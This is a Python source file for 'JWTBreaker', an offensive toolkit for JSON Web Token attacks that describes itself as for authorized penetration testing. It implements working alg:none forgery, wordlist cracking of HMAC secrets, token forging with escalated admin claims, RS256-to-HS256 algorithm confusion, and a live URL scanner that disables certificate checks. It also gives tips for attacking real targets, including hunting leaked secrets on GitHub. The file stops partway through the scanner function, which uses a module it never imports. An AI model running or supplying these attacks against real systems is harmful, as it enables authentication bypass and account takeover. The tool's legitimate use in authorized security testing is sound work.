#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════╗
║          JWTBreaker — JWT Security Testing Toolkit               ║
╠══════════════════════════════════════════════════════════════════╣
║  Author      : [Sharat Chandra]                                       ║
║  Language    : Python 3 — ZERO external libraries                ║
║  Purpose     : Offensive JWT testing for authorized bug bounty   ║
║                and penetration testing engagements               ║
║                                                                  ║
║  Usage : python3 jwt_attacker.py <command> [options]             ║
╚══════════════════════════════════════════════════════════════════╝

  Only use on applications you have written permission to test.

WHAT IS A JWT?
  JSON Web Token — a base64-encoded string used for authentication.
  Format: header.payload.signature  (three parts, dot-separated)

  Example:
    eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4ifQ.abc123

  If the server trusts a JWT without properly verifying it,
  an attacker can forge tokens, escalate privileges, or bypass auth.

ATTACKS THIS TOOL PERFORMS:
  decode   → Read and display a JWT (header + payload + expiry check)
  none     → "alg:none" attack — remove signature, server may accept it
  crack    → Brute-force the HMAC secret key using a wordlist
  forge    → Create a signed JWT with any claims using a known secret
  confuse  → RS256→HS256 algorithm confusion attack (needs public key)
  scan     → Scan a live URL for JWT in cookies/headers + auto-attack

COMMANDS:
  python3 jwt_attacker.py decode  <token>
  python3 jwt_attacker.py none    <token>
  python3 jwt_attacker.py crack   <token> <wordlist.txt>
  python3 jwt_attacker.py forge   <token> <secret> <claim=value> ...
  python3 jwt_attacker.py confuse <token> <pubkey.pem>
  python3 jwt_attacker.py scan    <url>

EXAMPLES:
  python3 jwt_attacker.py decode eyJhbGci...
  python3 jwt_attacker.py none   eyJhbGci...
  python3 jwt_attacker.py crack  eyJhbGci... /usr/share/wordlists/rockyou.txt
  python3 jwt_attacker.py forge  eyJhbGci... secretkey role=admin user=administrator
  python3 jwt_attacker.py scan   https://example.com
"""

import sys
import json
import hmac
import hashlib
import base64
import struct
import time
import os
import ssl
import socket
import http.client
from datetime import datetime, timezone
from urllib.parse  import urlparse
from urllib.request import urlopen, Request
from urllib.error   import URLError, HTTPError


# ══════════════════════════════════════════════════════════════════════════════
#  COLOURS — makes terminal output readable and professional
# ══════════════════════════════════════════════════════════════════════════════

class C:
    RED    = "\033[91m"
    GREEN  = "\033[92m"
    YELLOW = "\033[93m"
    BLUE   = "\033[94m"
    PURPLE = "\033[95m"
    CYAN   = "\033[96m"
    WHITE  = "\033[97m"
    BOLD   = "\033[1m"
    DIM    = "\033[2m"
    RESET  = "\033[0m"

def red(s):    return f"{C.RED}{s}{C.RESET}"
def green(s):  return f"{C.GREEN}{s}{C.RESET}"
def yellow(s): return f"{C.YELLOW}{s}{C.RESET}"
def blue(s):   return f"{C.BLUE}{s}{C.RESET}"
def cyan(s):   return f"{C.CYAN}{s}{C.RESET}"
def bold(s):   return f"{C.BOLD}{s}{C.RESET}"
def dim(s):    return f"{C.DIM}{s}{C.RESET}"


# ══════════════════════════════════════════════════════════════════════════════
#  JWT CORE — encode / decode without any library
# ══════════════════════════════════════════════════════════════════════════════

def b64_decode(data):
    """
    JWT uses URL-safe base64 WITHOUT padding (no = signs).
    Python's base64 module requires padding, so we add it back.

    Standard base64 length must be a multiple of 4.
    We pad with '=' until the length is divisible by 4.
    """
    data = data.strip()
    # Replace URL-safe chars with standard base64 chars
    data = data.replace("-", "+").replace("_", "/")
    # Add padding if needed
    padding = 4 - len(data) % 4
    if padding != 4:
        data += "=" * padding
    return base64.b64decode(data)


def b64_encode(data):
    """
    Encode bytes to JWT-style URL-safe base64 with no padding.
    """
    if isinstance(data, str):
        data = data.encode()
    encoded = base64.urlsafe_b64encode(data).decode()
    return encoded.rstrip("=")   # JWT strips padding


def parse_jwt(token):
    """
    Split a JWT into its three parts and decode header + payload.

    JWT structure:  HEADER.PAYLOAD.SIGNATURE
      Header   → JSON: algorithm and token type
      Payload  → JSON: claims (user data, roles, expiry)
      Signature→ HMAC or RSA signature (or empty for 'none')

    Returns dict with header, payload, signature, and raw parts.
    Returns None if the token is malformed.
    """
    parts = token.strip().split(".")
    if len(parts) != 3:
        print(red(f"[!] Invalid JWT — expected 3 parts, got {len(parts)}"))
        return None

    try:
        header_raw  = parts[0]
        payload_raw = parts[1]
        sig_raw     = parts[2]

        header  = json.loads(b64_decode(header_raw))
        payload = json.loads(b64_decode(payload_raw))

        return {
            "header":      header,
            "payload":     payload,
            "signature":   sig_raw,
            "raw_header":  header_raw,
            "raw_payload": payload_raw,
            "full_token":  token,
        }
    except Exception as e:
        print(red(f"[!] Could not parse JWT: {e}"))
        return None


def build_jwt(header, payload, secret=None, algorithm="HS256"):
    """
    Build a new JWT from header + payload dicts.

    HOW SIGNING WORKS (HS256):
      1. Encode header  → base64url
      2. Encode payload → base64url
      3. Join with dot  → "header.payload"  (this is the signing input)
      4. HMAC-SHA256 the signing input using the secret key
      5. Encode the signature → base64url
      6. Final token: "header.payload.signature"

    If secret is None or algorithm is "none" → unsigned token (no signature).
    """
    # Override algorithm in header
    header["alg"] = algorithm

    header_enc  = b64_encode(json.dumps(header,  separators=(",", ":")))
    payload_enc = b64_encode(json.dumps(payload, separators=(",", ":")))

    signing_input = f"{header_enc}.{payload_enc}".encode()

    if algorithm.lower() == "none" or secret is None:
        # alg:none attack — empty signature
        return f"{header_enc}.{payload_enc}."

    if algorithm == "HS256":
        sig = hmac.new(
            secret.encode() if isinstance(secret, str) else secret,
            signing_input,
            hashlib.sha256
        ).digest()
        return f"{header_enc}.{payload_enc}.{b64_encode(sig)}"

    if algorithm == "HS384":
        sig = hmac.new(
            secret.encode() if isinstance(secret, str) else secret,
            signing_input,
            hashlib.sha384
        ).digest()
        return f"{header_enc}.{payload_enc}.{b64_encode(sig)}"

    if algorithm == "HS512":
        sig = hmac.new(
            secret.encode() if isinstance(secret, str) else secret,
            signing_input,
            hashlib.sha512
        ).digest()
        return f"{header_enc}.{payload_enc}.{b64_encode(sig)}"

    raise ValueError(f"Unsupported algorithm: {algorithm}")


def verify_hs256(token, secret):
    """
    Check if a secret correctly signs a given JWT.
    Returns True if the signature matches, False otherwise.

    HOW VERIFICATION WORKS:
      Re-sign the header.payload with the candidate secret.
      If our computed signature == the token's signature → correct secret!
    """
    parts = token.split(".")
    if len(parts) != 3:
        return False

    signing_input = f"{parts[0]}.{parts[1]}".encode()
    expected_sig  = b64_decode(parts[2]) if parts[2] else b""

    try:
        computed_sig = hmac.new(
            secret.encode() if isinstance(secret, str) else secret,
            signing_input,
            hashlib.sha256
        ).digest()
        # hmac.compare_digest is constant-time comparison (prevents timing attacks)
        return hmac.compare_digest(computed_sig, expected_sig)
    except Exception:
        return False


# ══════════════════════════════════════════════════════════════════════════════
#  CLAIM ANALYSIS — highlight interesting / dangerous JWT claims
# ══════════════════════════════════════════════════════════════════════════════

# Claim names that are HIGH VALUE for privilege escalation
PRIVILEGE_CLAIMS = {
    "role", "roles", "group", "groups", "scope", "scopes",
    "permission", "permissions", "admin", "is_admin", "isAdmin",
    "is_staff", "isSuperuser", "superuser", "privilege",
    "access_level", "account_type", "user_type", "plan",
    "tier", "level", "type", "authority", "authorities",
}

# Standard JWT claims with their meaning
STANDARD_CLAIMS = {
    "iss": "Issuer — who created the token",
    "sub": "Subject — who the token is about (usually user ID)",
    "aud": "Audience — who the token is intended for",
    "exp": "Expiry — when the token expires (Unix timestamp)",
    "nbf": "Not Before — token invalid before this time",
    "iat": "Issued At — when the token was created",
    "jti": "JWT ID — unique identifier for this token",
}


def analyze_claims(payload):
    """
    Scan payload claims for security-relevant values.
    Highlights expiry status, privilege fields, sensitive data.
    """
    findings = []
    now      = time.time()

    # Expiry check
    exp = payload.get("exp")
    iat = payload.get("iat")

    if exp:
        exp_dt    = datetime.fromtimestamp(exp, tz=timezone.utc)
        remaining = int(exp - now)
        if remaining < 0:
            findings.append(("EXPIRED", f"Token expired {abs(remaining)//60} minutes ago — {exp_dt.strftime('%Y-%m-%d %H:%M')} UTC", "RED"))
        elif remaining < 300:
            findings.append(("EXPIRING", f"Token expires in {remaining}s — grab it fast!", "YELLOW"))
        else:
            findings.append(("VALID", f"Expires: {exp_dt.strftime('%Y-%m-%d %H:%M')} UTC ({remaining//3600}h remaining)", "GREEN"))
    else:
        findings.append(("NO_EXPIRY", "No 'exp' claim — token never expires!", "RED"))

    # Token age
    if iat:
        age = int(now - iat)
        iat_dt = datetime.fromtimestamp(iat, tz=timezone.utc)
        findings.append(("ISSUED", f"Issued {age//3600}h {(age%3600)//60}m ago — {iat_dt.strftime('%Y-%m-%d %H:%M')} UTC", "BLUE"))

    # Privilege escalation targets
    for key, value in payload.items():
        if key.lower() in PRIVILEGE_CLAIMS:
            findings.append(("PRIV_CLAIM", f"Privilege claim found: '{key}' = {json.dumps(value)}", "YELLOW"))

    # Sensitive data in payload
    sensitive_keys = {"password", "passwd", "secret", "token", "key", "api_key",
                      "ssn", "credit_card", "card_number", "cvv", "dob", "birth"}
    for key in payload:
        if key.lower() in sensitive_keys:
            findings.append(("SENSITIVE", f"Sensitive data in payload: '{key}'", "RED"))

    return findings


# ══════════════════════════════════════════════════════════════════════════════
#  ATTACK 1 — DECODE
#  Decode and display a JWT — no attack, just analysis
# ══════════════════════════════════════════════════════════════════════════════

def cmd_decode(token):
    """
    Decode a JWT and display all information.

    This is the first step in any JWT security test — understand what's inside
    before trying to attack it.

    WHAT TO LOOK FOR:
      - Algorithm: 'none', 'HS256', 'RS256'?
      - Any privilege claims (role, admin, is_admin)?
      - Expiry — is it already expired?
      - User identifiers — sub, user_id, email
      - Sensitive data that shouldn't be in a token
    """
    print(bold(blue("\n  ╔══════════════════════════════════╗")))
    print(bold(blue("  ║       JWT DECODER / ANALYZER     ║")))
    print(bold(blue("  ╚══════════════════════════════════╝\n")))

    jwt = parse_jwt(token)
    if not jwt:
        return

    # ── Header ──
    print(bold("  ── HEADER ─────────────────────────────"))
    alg = jwt["header"].get("alg", "?")
    typ = jwt["header"].get("typ", "?")

    alg_color = red(alg) if alg.lower() == "none" else (
                yellow(alg) if alg.startswith("RS") else green(alg))

    print(f"  Algorithm (alg) : {alg_color}")
    print(f"  Type      (typ) : {typ}")
    for k, v in jwt["header"].items():
        if k not in ["alg", "typ"]:
            print(f"  {k:<16}: {v}")

    # ── Payload ──
    print(bold("\n  ── PAYLOAD ─────────────────────────────"))
    for k, v in jwt["payload"].items():
        hint = dim(f"  ← {STANDARD_CLAIMS[k]}") if k in STANDARD_CLAIMS else ""
        val_str = str(v)

        # Highlight privilege claims in yellow
        if k.lower() in PRIVILEGE_CLAIMS:
            val_display = yellow(val_str)
        else:
            val_display = cyan(val_str)

        print(f"  {k:<20}: {val_display}{hint}")

    # ── Signature ──
    print(bold("\n  ── SIGNATURE ───────────────────────────"))
    sig = jwt["signature"]
    if not sig:
        print(f"  {red('EMPTY')} — alg:none or unsigned token!")
    else:
        print(f"  {sig[:40]}... ({len(sig)} chars)")
        print(f"  {dim('(Cannot verify without the secret key)')}")

    # ── Security Analysis ──
    print(bold("\n  ── SECURITY ANALYSIS ───────────────────"))
    findings = analyze_claims(jwt["payload"])
    for severity, message, color in findings:
        label  = f"[{severity}]"
        c_func = {"RED": red, "YELLOW": yellow, "GREEN": green, "BLUE": blue}.get(color, str)
        print(f"  {c_func(label):<20}  {message}")

    # Algorithm-specific warnings
    if alg.lower() == "none":
        print(f"\n  {red('[!]')} Algorithm is 'none' — this token has NO signature!")
        print(f"       The server may accept any payload without verification.")

    if alg.upper() in ["HS256", "HS384", "HS512"]:
        print(f"\n  {yellow('[*]')} HMAC algorithm — try cracking the secret with: crack command")

    if alg.upper().startswith("RS") or alg.upper().startswith("ES"):
        print(f"\n  {yellow('[*]')} Asymmetric algorithm — try RS256→HS256 confusion: confuse command")

    print()
    return jwt


# ══════════════════════════════════════════════════════════════════════════════
#  ATTACK 2 — ALG:NONE
#  Remove the signature — some servers accept unsigned tokens
# ══════════════════════════════════════════════════════════════════════════════

def cmd_none_attack(token):
    """
    The 'alg:none' attack — one of the most famous JWT vulnerabilities.

    THE VULNERABILITY:
      JWT spec originally allowed algorithm = "none" meaning "no signature needed".
      Some libraries/servers honour this and skip signature verification entirely.
      An attacker can decode any JWT, modify the payload, strip the signature,
      set alg to 'none', and the server accepts it as valid!

    HOW WE EXPLOIT IT:
      1. Decode the original token
      2. Change alg in header to "none"
      3. Modify payload (escalate role, change user ID, etc.)
      4. Remove the signature
      5. Send the forged token — server may accept it

    VARIATIONS WE TEST:
      - "none"  (lowercase)
      - "None"  (capitalized)
      - "NONE"  (uppercase)
      - "nOnE"  (mixed case)
      Some libraries do case-sensitive checks, others don't.

    REAL WORLD IMPACT:
      CVE-2015-9235 — Critical vulnerability in many JWT libraries
      Allows complete authentication bypass → admin access without credentials
    """
    print(bold(blue("\n  ╔══════════════════════════════════╗")))
    print(bold(blue("  ║      ALG:NONE ATTACK GENERATOR   ║")))
    print(bold(blue("  ╚══════════════════════════════════╝\n")))

    jwt = parse_jwt(token)
    if not jwt:
        return

    print(bold("  Original token info:"))
    print(f"  Algorithm  : {jwt['header'].get('alg')}")
    print(f"  Payload    : {json.dumps(jwt['payload'])}\n")

    # Generate variations of "none"
    none_variants = ["none", "None", "NONE", "nOnE", "nonE", "NoNe"]

    forged_tokens = []

    print(bold(f"  Generated {len(none_variants)} forged tokens:\n"))
    print(f"  {'Variant':<10}  Token")
    print(f"  {'─'*8}  {'─'*60}")

    for variant in none_variants:
        forged_header = dict(jwt["header"])
        forged_header["alg"] = variant

        h_enc = b64_encode(json.dumps(forged_header, separators=(",", ":")))
        p_enc = jwt["raw_payload"]   # Keep original payload unchanged

        # alg:none token has empty signature (trailing dot but nothing after)
        forged = f"{h_enc}.{p_enc}."
        forged_tokens.append({"variant": variant, "token": forged})

        print(f"  {yellow(variant):<10}  {dim(forged[:60])}...")

    print(bold("\n  Modified payloads (common privilege escalation targets):\n"))

    # Try escalating common privilege claims
    escalation_payloads = {}
    payload_copy = dict(jwt["payload"])

    for key, value in payload_copy.items():
        if key.lower() in PRIVILEGE_CLAIMS:
            escalation_payloads[key] = value

    if escalation_payloads:
        for priv_key, original_val in escalation_payloads.items():
            modified_payload = dict(payload_copy)

            # Try common escalation values
            if isinstance(original_val, bool):
                modified_payload[priv_key] = True
            elif isinstance(original_val, str):
                if original_val.lower() in ["user", "guest", "member", "viewer"]:
                    modified_payload[priv_key] = "admin"
                else:
                    modified_payload[priv_key] = "admin"
            elif isinstance(original_val, int):
                modified_payload[priv_key] = 1

            # Remove expiry for persistent access
            if "exp" in modified_payload:
                modified_payload.pop("exp")

            forged = build_jwt({"alg": "none", "typ": "JWT"}, modified_payload, secret=None, algorithm="none")
            forged_tokens.append({"variant": f"escalated_{priv_key}", "token": forged, "payload": modified_payload})

            print(f"  {yellow('[ESCALATED]')} Modified '{priv_key}': {original_val} → {modified_payload[priv_key]}")
            print(f"  Token: {dim(forged[:70])}...\n")
    else:
        print(f"  {dim('  No privilege claims found to escalate.')}")
        print(f"  {yellow('  Tip: Manually modify the payload using the forge command.')}")

    # Save to file
    out_file = f"none_attack_{int(time.time())}.txt"
    with open(out_file, "w") as f:
        f.write("=== ALG:NONE ATTACK RESULTS ===\n\n")
        f.write(f"Original token: {token}\n")
        f.write(f"Original payload: {json.dumps(jwt['payload'], indent=2)}\n\n")
        for t in forged_tokens:
            f.write(f"Variant: {t['variant']}\n")
            f.write(f"Token  : {t['token']}\n\n")

    print(f"\n  {green('[+]')} All forged tokens saved to: {bold(out_file)}")
    print(f"\n  {bold('HOW TO TEST:')}")
    print(f"  1. Copy a forged token from above")
    print(f"  2. Replace the Authorization header in Burp Suite / browser DevTools")
    print(f"  3. If the server returns 200 → VULNERABLE! → Critical finding!\n")


# ══════════════════════════════════════════════════════════════════════════════
#  ATTACK 3 — BRUTE FORCE SECRET KEY
#  Try thousands of passwords to find the HMAC signing secret
# ══════════════════════════════════════════════════════════════════════════════

def cmd_crack(token, wordlist_path):
    """
    Brute-force the HMAC secret used to sign a JWT.

    WHY THIS WORKS:
      HMAC-SHA256 tokens (alg: HS256) are signed with a secret string.
      If that secret is weak (e.g. "secret", "password123", company name),
      an attacker can try thousands of candidates until one matches.

    HOW WE VERIFY A CANDIDATE:
      Re-sign the original header.payload with the candidate secret.
      If our signature == the token's signature → we found the secret!
      Then we can forge any JWT we want with that secret.

    PROCESS:
      1. Split token into header.payload and signature
      2. For each word in wordlist:
         a. HMAC-SHA256(header.payload, candidate_word)
         b. Compare result to token's signature
         c. If match → secret found!

    IMPACT:
      Finding the secret = complete authentication bypass.
      You can create admin tokens, change any user's claims, never expire.

    TIPS FOR REAL TARGETS:
      - Try rockyou.txt first
      - Try company name, domain name, app name (many devs use these)
      - Try "secret", "password", "jwt_secret", "your-256-bit-secret"
      - Check GitHub for leaked .env files with JWT_SECRET=
    """
    print(bold(blue("\n  ╔══════════════════════════════════╗")))
    print(bold(blue("  ║       JWT SECRET CRACKER         ║")))
    print(bold(blue("  ╚══════════════════════════════════╝\n")))

    jwt = parse_jwt(token)
    if not jwt:
        return

    alg = jwt["header"].get("alg", "").upper()
    if not alg.startswith("HS"):
        print(red(f"[!] Token uses {alg} — brute force only works on HS256/HS384/HS512"))
        print(yellow("    For RS256, use the confuse command instead."))
        return

    print(f"  Algorithm  : {green(alg)}")
    print(f"  Subject    : {jwt['payload'].get('sub', 'N/A')}")
    print(f"  Wordlist   : {wordlist_path}\n")

    # Count lines for progress display
    try:
        with open(wordlist_path, "r", errors="ignore") as f:
            total = sum(1 for _ in f)
    except FileNotFoundError:
        print(red(f"[!] Wordlist not found: {wordlist_path}"))
        return

    print(f"  [*] Starting crack — {total:,} candidates to try...")
    print(f"  {dim('Press Ctrl+C to stop early')}\n")

    start     = time.time()
    tried     = 0
    found     = None
    last_print = 0

    # Select hash function based on algorithm
    hash_func = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}.get(alg, hashlib.sha256)

    signing_input   = f"{jwt['raw_header']}.{jwt['raw_payload']}".encode()
    expected_sig    = b64_decode(jwt["signature"]) if jwt["signature"] else b""

    try:
        with open(wordlist_path, "r", errors="ignore") as f:
            for line in f:
                candidate = line.rstrip("\n")
                tried += 1

                # Compute HMAC with this candidate
                computed = hmac.new(
                    candidate.encode("utf-8"),
                    signing_input,
                    hash_func
                ).digest()

                if hmac.compare_digest(computed, expected_sig):
                    found = candidate
                    break

                # Progress update every 50,000 attempts
                now = time.time()
                if tried % 50000 == 0 or (now - last_print) > 2:
                    elapsed  = now - start
                    rate     = int(tried / elapsed) if elapsed > 0 else 0
                    pct      = (tried / total) * 100
                    eta      = int((total - tried) / rate) if rate > 0 else 0
                    print(f"\r  [{pct:5.1f}%]  {tried:>8,} / {total:,}  |  {rate:,}/sec  |  ETA: {eta}s  ", end="", flush=True)
                    last_print = now

    except KeyboardInterrupt:
        print(f"\n\n  {yellow('[*] Stopped by user')}")

    elapsed = round(time.time() - start, 2)
    print(f"\r  Tried {tried:,} candidates in {elapsed}s                          ")

    if found:
        print(f"\n  {green(bold('[!!! SECRET FOUND !!!]'))}")
        print(f"  Secret key : {bold(green(repr(found)))}")
        print(f"\n  {bold('What you can do now:')}")
        print(f"  1. Forge any token: python3 jwt_attacker.py forge <token> {repr(found)} role=admin")
        print(f"  2. Remove expiry, escalate privilege, change user IDs")
        print(f"  3. This is a HIGH/CRITICAL severity finding — report it!\n")

        # Auto-generate an admin token as proof of concept
        forged_payload = dict(jwt["payload"])
        for key in list(forged_payload.keys()):
            if key.lower() in PRIVILEGE_CLAIMS:
                if isinstance(forged_payload[key], bool):
                    forged_payload[key] = True
                elif isinstance(forged_payload[key], str):
                    forged_payload[key] = "admin"
                elif isinstance(forged_payload[key], int):
                    forged_payload[key] = 1
        if "exp" in forged_payload:
            forged_payload["exp"] = int(time.time()) + 86400 * 365  # 1 year

        forged_token = build_jwt(dict(jwt["header"]), forged_payload, secret=found, algorithm=alg)
        print(f"  {bold('Auto-forged admin token (PoC):')}")
        print(f"  {green(forged_token)}\n")
    else:
        print(f"\n  {yellow('[*] Secret not found in wordlist')}")
        print(f"  Tried {tried:,} candidates — try a bigger wordlist or common values:")
        print(f"  Common JWT secrets: secret, password, jwt_secret, changeme,")
        print(f"                      your-256-bit-secret, supersecret, 1234567890\n")


# ══════════════════════════════════════════════════════════════════════════════
#  ATTACK 4 — FORGE
#  Create a signed JWT with custom claims
# ══════════════════════════════════════════════════════════════════════════════

def cmd_forge(token, secret, claim_overrides):
    """
    Forge a new JWT with modified claims using a known secret.

    WHEN TO USE THIS:
      - After cracking the secret with the crack command
      - After finding the secret in source code / .env / GitHub leak
      - When testing if a server properly validates claims

    WHAT WE CAN CHANGE:
      - role → "admin" (privilege escalation)
      - user_id → another user's ID (IDOR / horizontal privilege escalation)
      - email → admin@company.com
      - exp → far future (token that never expires)
      - Any claim the application uses for authorization

    HOW IT WORKS:
      1. Parse the original token to get the header and payload
      2. Apply your claim overrides (role=admin, user_id=1, etc.)
      3. Re-sign with the known secret
      4. The resulting token is a valid, server-trusted JWT
    """
    print(bold(blue("\n  ╔══════════════════════════════════╗")))
    print(bold(blue("  ║         JWT TOKEN FORGER         ║")))
    print(bold(blue("  ╚══════════════════════════════════╝\n")))

    jwt = parse_jwt(token)
    if not jwt:
        return

    alg = jwt["header"].get("alg", "HS256")

    # First verify the secret is correct
    if not verify_hs256(token, secret) and alg == "HS256":
        print(yellow("  [!] Warning: Secret does not verify against this token."))
        print(yellow("      The forged token may be rejected by the server."))
        print(yellow("      Proceeding anyway...\n"))
    elif alg == "HS256":
        print(green("  [✓] Secret verified — correct key!\n"))

    # Show original payload
    print(bold("  Original payload:"))
    for k, v in jwt["payload"].items():
        print(f"    {k}: {v}")

    # Apply claim overrides
    new_payload = dict(jwt["payload"])

    for override in claim_overrides:
        if "=" not in override:
            print(yellow(f"  [!] Skipping '{override}' — use format: claim=value"))
            continue
        key, _, raw_val = override.partition("=")
        key = key.strip()

        # Try to parse value as int/bool/JSON, else keep as string
        try:
            if raw_val.lower() == "true":
                val = True
            elif raw_val.lower() == "false":
                val = False
            elif raw_val.isdigit():
                val = int(raw_val)
            else:
                val = json.loads(raw_val)
        except Exception:
            val = raw_val

        new_payload[key] = val

    print(bold("\n  Modified payload:"))
    for k, v in new_payload.items():
        original = jwt["payload"].get(k)
        if original != v:
            print(f"    {yellow(k)}: {dim(str(original))} → {green(str(v))}")
        else:
            print(f"    {k}: {v}")

    # Build forged token
    forged_token = build_jwt(dict(jwt["header"]), new_payload, secret=secret, algorithm=alg)

    print(bold(f"\n  Forged Token ({alg}):"))
    print(f"  {green(forged_token)}")

    # Save to file
    out_file = f"forged_jwt_{int(time.time())}.txt"
    with open(out_file, "w") as f:
        f.write("=== FORGED JWT ===\n\n")
        f.write(f"Original : {token}\n")
        f.write(f"Secret   : {secret}\n")
        f.write(f"Algorithm: {alg}\n")
        f.write(f"Payload  : {json.dumps(new_payload, indent=2)}\n\n")
        f.write(f"Forged   : {forged_token}\n")

    print(f"\n  {green('[+]')} Saved to: {bold(out_file)}")
    print(f"\n  {bold('How to use:')}")
    print(f"  Replace the token in Authorization: Bearer <token>")
    print(f"  Or in the cookie: token={forged_token[:30]}...\n")


# ══════════════════════════════════════════════════════════════════════════════
#  ATTACK 5 — RS256 → HS256 ALGORITHM CONFUSION
#  Trick server into using public key as HMAC secret
# ══════════════════════════════════════════════════════════════════════════════

def cmd_confuse(token, pubkey_path):
    """
    Algorithm Confusion Attack: RS256 → HS256.

    THE VULNERABILITY:
      Asymmetric JWT (RS256) uses:
        Private key to SIGN   (only the server knows this)
        Public key  to VERIFY (anyone can download this)

      The confusion attack tricks the server into verifying an HS256
      token using the PUBLIC KEY as the HMAC secret.

    HOW THE ATTACK WORKS:
      1. Download the server's public key (usually at /.well-known/jwks.json)
      2. Create a HS256 token signed with the PUBLIC KEY as the secret
      3. Change the header's "alg" to "HS256"
      4. If the library code is like: verify(token, key) without checking alg
         → it uses the public key as HMAC secret
         → your token is valid!

    CVE-2016-10555 affected many JWT libraries.
    Still found in real applications today.

    HOW TO GET THE PUBLIC KEY:
      curl https://target.com/.well-known/jwks.json
      curl https://target.com/oauth/public_key
      curl https://target.com/api/auth/certs
    """
    print(bold(blue("\n  ╔══════════════════════════════════╗")))
    print(bold(blue("  ║   RS256→HS256 CONFUSION ATTACK   ║")))
    print(bold(blue("  ╚══════════════════════════════════╝\n")))

    jwt = parse_jwt(token)
    if not jwt:
        return

    alg = jwt["header"].get("alg", "")
    if not alg.upper().startswith("RS"):
        print(yellow(f"  [!] Token uses {alg}, not RS256."))
        print(yellow("      This attack targets RS256/RS384/RS512 tokens."))
        if alg.upper().startswith("HS"):
            print(yellow("      For HS256 tokens, use the crack command instead."))
        return

    # Load the public key file
    try:
        with open(pubkey_path, "rb") as f:
            pubkey_bytes = f.read()
    except FileNotFoundError:
        print(red(f"  [!] Public key file not found: {pubkey_path}"))
        print(yellow("\n  HOW TO GET THE PUBLIC KEY:"))
        print(yellow("  1. curl https://target.com/.well-known/jwks.json"))
        print(yellow("  2. curl https://target.com/api/auth/certs"))
        print(yellow("  3. Check GitHub for the target's public key"))
        print(yellow("  4. Save it as pubkey.pem and re-run this command\n"))
        return

    print(f"  Original algorithm : {alg}")
    print(f"  Public key file    : {pubkey_path} ({len(pubkey_bytes)} bytes)")
    print(f"  Attack target      : Using public key as HS256 HMAC secret\n")

    # Modify claims for privilege escalation
    new_payload = dict(jwt["payload"])
    escalated   = []

    for key, value in new_payload.items():
        if key.lower() in PRIVILEGE_CLAIMS:
            if isinstance(value, bool):
                new_payload[key] = True
            elif isinstance(value, str):
                new_payload[key] = "admin"
            elif isinstance(value, int):
                new_payload[key] = 1
            escalated.append(f"{key}: {value} → {new_payload[key]}")

    if "exp" in new_payload:
        new_payload["exp"] = int(time.time()) + 86400 * 365

    # Build HS256 token signed with public key as secret
    new_header = dict(jwt["header"])
    new_header["alg"] = "HS256"

    try:
        forged_token = build_jwt(new_header, new_payload, secret=pubkey_bytes, algorithm="HS256")

        print(green("  [+] Forged HS256 token (signed with public key):"))
        print(f"  {green(forged_token[:80])}...")

        if escalated:
            print(bold("\n  Claims escalated:"))
            for e in escalated:
                print(f"    {yellow(e)}")

        out_file = f"confusion_attack_{int(time.time())}.txt"
        with open(out_file, "w") as f:
            f.write("=== RS256→HS256 CONFUSION ATTACK ===\n\n")
            f.write(f"Original token : {token}\n")
            f.write(f"Public key file: {pubkey_path}\n")
            f.write(f"Forged token   : {forged_token}\n")
            f.write(f"New payload    : {json.dumps(new_payload, indent=2)}\n")

        print(f"\n  {green('[+]')} Saved to: {bold(out_file)}")
        print(f"\n  {bold('To test:')}")
        print(f"  Send the forged token as: Authorization: Bearer {forged_token[:40]}...")
        print(f"  If the server returns 200 → CRITICAL vulnerability!\n")

    except Exception as e:
        print(red(f"  [!] Error building forged token: {e}\n"))


# ══════════════════════════════════════════════════════════════════════════════
#  ATTACK 6 — LIVE URL SCANNER
#  Fetch a URL, extract JWT from cookies/headers, auto-analyse it
# ══════════════════════════════════════════════════════════════════════════════

def cmd_scan(url):
    """
    Scan a live target URL for JWT tokens.

    WHAT WE DO:
      1. Send a GET request to the target URL
      2. Look for JWTs in:
         - Cookies (token, jwt, access_token, auth, session)
         - Response headers (Authorization, X-Auth-Token, X-JWT)
         - Response body (JSON APIs often return tokens)
      3. Auto-decode any found JWTs
      4. Report algorithm, claims, expiry, privilege fields
      5. Tell you which attacks to try next

    WHY THIS IS USEFUL:
      Many apps expose JWTs in places devs forget to secure:
      - Login pages set token cookies
      - API endpoints return access_token in JSON body
      - Some apps put JWTs in custom headers
    """
    print(bold(blue("\n  ╔══════════════════════════════════╗")))
    print(bold(blue("  ║        LIVE JWT SCANNER          ║")))
    print(bold(blue("  ╚══════════════════════════════════╝\n")))

    print(f"  [*] Scanning: {cyan(url)}")

    ssl_ctx = ssl.create_default_context()
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode    = ssl.CERT_NONE

    headers_to_send = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "application/json, text/html, */*",
    }

    found_tokens = []

    try:
        req  = Request(url, headers=headers_to_send)
        resp = urlopen(req, timeout=8, context=ssl_ctx)

        resp_headers = dict(resp.headers)
        body         = resp.read(20000).decode("utf-8", errors="ignore")

        # Check response headers for JWT
        for hname, hval in resp_headers.items():
            if any(k in hname.lower() for k in ["auth", "token", "jwt"]):
                if hval.count(".") == 2 and len(hval) > 30:
                    found_tokens.append({"location": f"Header: {hname}", "token": hval.split()[-1]})

        # Check cookies
        cookie_header = resp_headers.get("Set-Cookie", "")
        cookie_names  = ["token", "jwt", "access_token", "auth_token",
                         "session_token", "id_token", "bearer"]
        for cname in cookie_names:
            pattern = rf"{cname}=([A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]*)"
            for match in re.finditer(pattern, cookie_header, re.IGNORECASE):
                found_tokens.append({"location": f"Cookie: {cname}", "token": match.group(1)})

        # Check JSON body for tokens
        jwt_pattern = r"eyJ[A-Za-z0-9\-_]{10,}\.[A-Za-z0-9\-_]{10,}\.[A-Za-z0-9\-_]*"
        for match in re.finditer(jwt_pattern, body):
            candidate = match.group(0)
            if parse_jwt(candidate):
                found_tokens.append({"location": "Response body", "token": candidate})

        # Check for JWKS endpoint
        parsed   = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"
        jwks_paths = ["/.well-known/jwks.json", "/api/auth/keys", "/oauth/jwks"]
        for jpath in jwks_paths:
            try:
                jr = urlopen(Request(base_url + jpath, headers=headers_to_send), timeout=4, context=ssl_ctx)
                if jr.status == 200:
                    print(f"\n  {yellow('[*]')} JWKS endpoint found: {base_url + jpath}")
